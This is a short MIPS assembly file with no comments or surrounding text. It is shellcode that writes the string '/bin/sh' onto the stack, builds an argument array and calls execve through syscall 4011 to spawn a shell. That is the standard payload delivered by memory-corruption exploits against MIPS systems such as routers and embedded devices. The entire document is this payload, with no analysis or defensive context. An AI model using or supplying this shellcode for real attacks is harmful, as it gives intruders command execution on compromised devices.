.set noreorder
.set noat
.text
.globl _start
_start:
    addiu $sp, $sp, -32
    lui   $t0, 0x2f62
    ori   $t0, $t0, 0x696e
    sw    $t0, 0($sp)
    lui   $t0, 0x2f73
    ori   $t0, $t0, 0x6800
    sw    $t0, 4($sp)
    sw    $zero, 8($sp)
    addiu $a0, $sp, 0
    sw    $a0, 12($sp)
    sw    $zero, 16($sp)
    addiu $a1, $sp, 12
    addu  $a2, $zero, $zero
    addiu $v0, $zero, 4011
    syscall
